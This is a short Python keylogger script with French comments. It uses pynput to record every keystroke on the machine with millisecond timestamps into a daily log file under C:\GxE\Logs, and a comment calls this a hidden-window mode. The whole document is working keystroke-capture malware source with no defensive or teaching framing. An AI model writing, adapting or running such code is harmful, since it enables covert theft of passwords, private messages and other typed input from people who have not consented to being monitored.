import pynput.keyboard as kb
from datetime import datetime
import os

USB_PATH = os.path.expandvars(r"C:\GxE\Logs")
OUTPUT_FILE = None

def setup():
    """Préparer le dossier"""
    if not os.path.exists(USB_PATH):
        os.makedirs(USB_PATH)
    
    OUTPUT_FILE = os.path.join(USB_PATH, f"keylog_{datetime.now().strftime('%Y%m%d')}.txt")
    return OUTPUT_FILE

def log(key):
    """Enregistrer dans le fichier"""
    try:
        timestamp = datetime.now().strftime("%H:%M:%S.%f")[:-3]
        key_name = str(key).replace('Key', '').replace("'", '')
        
        with open(OUTPUT_FILE, 'a') as f:
            f.write(f"[{timestamp}] {key_name}\n")
    except Exception:
        pass

def display(key):
    """Afficher sur l'écran"""
    try:
        key_name = str(key).replace('Key', '').replace("'", '')
        print(f"\r\033[32m⌨️  {key_name}\033[0m", end='', flush=True)
    except Exception:
        pass

# Initialisation
OUTPUT_FILE = setup()

print("✅ Démarrage - Appuyez sur Ctrl+C pour arrêter\n")

# Lancer l'écouteur (mode fenêtre cachée)
with kb.Listener(on_press=display, on_release=log) as listener:
    listener.join()
